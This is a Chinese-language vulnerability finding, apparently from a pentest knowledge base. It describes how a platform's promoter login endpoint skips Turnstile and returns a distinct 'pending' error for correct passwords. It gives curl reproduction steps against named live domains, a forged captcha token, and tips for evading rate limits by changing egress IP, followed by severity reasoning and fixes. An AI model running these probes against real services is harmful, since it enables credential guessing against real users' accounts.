# /api/promoter/login：无 Turnstile + 400 PROMOTER_PENDING 状态分裂 = 免人机的「凭据正确性 + 审批态」二合一 oracle

## 一句话判据
同一个账号发三种登录，响应三分裂：

| 输入 | 状态码 / 长度 | body |
|---|---|---|
| 密码正确 + 账号 pending | **400 / 126B** | `{"success":false,"error":{"code":"PROMOTER_PENDING","message":"您的申请仍在审核中，请耐心等待邮件通知。"}}` |
| 密码错误（账号存在） | **401 / 86B** | `{"success":false,"error":{"code":"UNAUTHORIZED","message":"账号或密码错误。"}}` |
| 账号不存在 | **401 / 86B** | 与上一行**逐字节相同** |

→ 状态码与响应体双分裂：在 pending 账号上，「密码猜对」有一个明确可观测的成功信号；同时任何人只要凭据正确就能读到账号审批态。
→ 登录面完全不校验 Turnstile：附加任意伪造 `turnstileToken` 与不传 token，响应 **md5 完全相同**。
→ 对照：`/api/promoter/apply` 无 token 一律 403 `TURNSTILE_FAILED`——人机门只挂在注册侧，排除「Turnstile 整体未部署」的误判。

## 前置条件
- 目标为「统一 API 域 + 多品牌前端域」的自研代充 / 虚拟商品平台（前端 bundle 注入 `X-Site-Host` / `X-Site-Assertion`）。
- **一个处于 pending 审批态的自助注册 promoter 账号（关键前提）**。注册侧（apply）挂 Turnstile，需要真点过去：headless 可用 `xvfb + chromium + playwright` 点击 Turnstile 取 token，或人工点击。注册成功后账号停在 pending，等待邮件审批。
- 打登录口零会话、零 Cookie 即可，不需要任何 assertion。
- **必须直连**：`curl --noproxy '*'`。走平台 mitm 代理会统一出口 IP、可能改写响应，是本条第一假阴性来源。
- 限流：本条只发了 7 次 login，**未实测阈值**。同平台既有条目已测得「5 次 / 15 分钟 / 出口 IP，promoter / agent / admin 三登录口共用一桶」。复用时按 ≥3.2s/发留间隔；出现 429 按该口径处置，不要误判成接口异常。

## 复现步骤

```bash
API=https://api.<平台域>      # 实例：api.ailighthousehub.com
WEB=https://<品牌站域>        # 实例：claude360.pro
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'
ACC='<本轮自建 pending 账号>'
PWD='<该账号密码>'
```

### 1) 正确凭据 + pending → 400 PROMOTER_PENDING
```bash
curl -sS --noproxy '*' -A "$UA" -H "$J" \
  -d "{\"account\":\"$ACC\",\"password\":\"$PWD\"}" \
  "$API/api/promoter/login" -w '\n[%{http_code} %{size_download}B]\n'
```
命中：`HTTP 400 / 126B`，`code=PROMOTER_PENDING`。

### 2) 同凭据 + 伪造 turnstileToken → 响应逐字节相同（证明登录不校验人机）
```bash
curl -sS --noproxy '*' -A "$UA" -H "$J" \
  -d "{\"account\":\"$ACC\",\"password\":\"$PWD\",\"turnstileToken\":\"XXXX.DUMMY.TOKEN.XXXX\"}" \
  "$API/api/promoter/login" -w '\n[%{http_code} %{size_download}B]\n'
```
判据：仍 `400 / 126B`，取 md5 与上一步**完全相同**（本轮为 `26f764dafc7aa85c465685366e36da99`）。
比较 md5 而不是肉眼看 body，是本条唯一可靠的判据形式。

### 3) 错密码 → 401 UNAUTHORIZED
```bash
curl -sS --noproxy '*' -A "$UA" -H "$J" \
  -d "{\"account\":\"$ACC\",\"password\":\"WrongPass!95235\"}" \
  "$API/api/promoter/login" -w '\n[%{http_code} %{size_download}B]\n'
```
命中：`HTTP 401 / 86B`，`code=UNAUTHORIZED`。

### 4) 不存在账号 → 与第 3 步逐字节相同（排除账号存在性泄露）
```bash
curl -sS --noproxy '*' -A "$UA" -H "$J" \
  -d '{"account":"nobody<随机数>@mailinator.com","password":"Aa12345678"}' \
  "$API/api/promoter/login" -w '\n[%{http_code} %{size_download}B]\n'
```
命中：`HTTP 401 / 86B`，md5 与第 3 步一致。

### 5) 正控：注册侧确实有人机门
```bash
# 需要先匿名取站点断言（Host 声明型 HMAC，约 10 分钟 TTL，不绑会话）
AS=$(curl -sS --noproxy '*' -A "$UA" "$API/api/content/site?host=<品牌站域>" \
     | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["assertion"])')
curl -sS --noproxy '*' -A "$UA" -H "$J" -H "X-Site-Host: <品牌站域>" -H "X-Site-Assertion: $AS" \
  -d '{"email":"probe@example.invalid"}' "$API/api/promoter/apply" -w '\n[%{http_code} %{size_download}B]\n'
```
命中：`403 / 102B`，`code=TURNSTILE_FAILED`。

### 6) 顺手确认「没有会话泄漏」
7 次 login 响应全部**零 Set-Cookie**、body 无 token 字段 ⇒ 未取得任何会话，问题只是 oracle 而不是登录绕过。

## 结论口径（写报告照抄）
- 「promoter 登录未纳入人机验证覆盖范围」：配置自称 `required=true`，但 `actions` 只映射 `agent_apply`/`promoter_apply`；登录链路前端不取 token、服务端不校验，伪 token 与无 token 响应 md5 一致。
- 「pending 态构成凭据正确性 oracle」：正确凭据在 pending 账号上返回独立 `400 PROMOTER_PENDING`，与错密码/不存在账号的 `401 UNAUTHORIZED` 状态码与字节双分裂，因此在 pending 账号上可无验证码地判定密码是否猜对。
- 「同时泄露账号审批态」：持正确凭据者可读到「审核中」这一业务状态。
- 影响边界（必须一并写，否则定级虚高）：**不泄露账号是否存在**（错密码与不存在账号 86B 逐字节相同）；**未取得会话**；受影响面限于 pending 状态的 promoter 账号；受限流约束。故定 **low**。

## 常见失败原因（踩坑表）
| 现象 | 原因 / 处置 |
|---|---|
| 拿不到 400 PROMOTER_PENDING，正确凭据直接 200 | 账号已被审批通过（状态离开 pending），走的是正常登录分支；换一个新注册未审批的账号复测 |
| 一直是 401，且与不存在账号同形 | 密码确实错了，或注册没成功（apply 撞过 TURNSTILE_FAILED 时账号根本没建） |
| 400 `INVALID_INPUT` | body 缺字段（空 `{}`）；空 body 也不计入限流计数，会掩盖判据，必须发完整 `account`+`password` |
| 429 `TOO_MANY_REQUESTS` | 出口 IP 桶满（同平台 5 次/15 分钟，promoter/agent/admin 共用）；等 retry-after 或换干净出口，不要继续硬打 |
| 401 `SITE_ASSERTION_REQUIRED` | 这是 apply 等端点族的要求，需 `X-Site-Host` + `X-Site-Assertion`；先匿名 `GET /api/content/site?host=<品牌站域>` 取断言 |
| 响应被改写 / TLS EOF / 000 | 走了平台 mitm 代理；改 `--noproxy '*'` 直连 |
| login 也返回 403 `TURNSTILE_FAILED` | 该实例确实给登录接了人机验证，本条不成立；换方向（如 apply/login 的 action 绑定、限流键） |
| 429 但 retry-after 恒为 900 | 可能是边缘反代/WAF 而非应用桶；看 body 是否为 `{"error":{"code":"TOO_MANY_REQUESTS"}}` 确认应用层 |

## 修复建议
1. 把 `promoter_login` / `agent_login` / `admin_login` 纳入 `actions` 映射，前端登录调用链取 token 并在服务端口令校验**之前**强制 siteverify。
2. pending 账号在口令正确时不要返回独立 error code（`PROMOTER_PENDING`）；要么与 `UNAUTHORIZED` 统一响应，要么把口令校验推迟到审批通过后，避免把「密码猜对」变成可观测信号。
3. 登录限流增加账号维度（账号+IP 双桶），并对 `_login` 系列统一走同一中间件。

## 与既有条目的关系
- `chatgpt360-promoter-agent-login-no-turnstile-ip-bucket-rotat`（同平台、同端点）：覆盖「登录无 Turnstile + 限流仅按出口 IP 记账可轮换绕过」。本条补的是**另一个利用面**——`400 PROMOTER_PENDING` 状态分裂构成的凭据正确性 oracle，并修正该条「错误码统一 UNAUTHORIZED、无 oracle」的表述：错密码与不存在账号确实不可区分，但「正确密码 + pending」是第三个可区分分支。两条需一起读，否则会低估或误判。
- `promoter-password-reset-verifycode-no-account-lockout-ip-buc`（同平台密码找回）：同一类「登录/找回侧缺账号级锁定」的家族问题，可作组合叙事。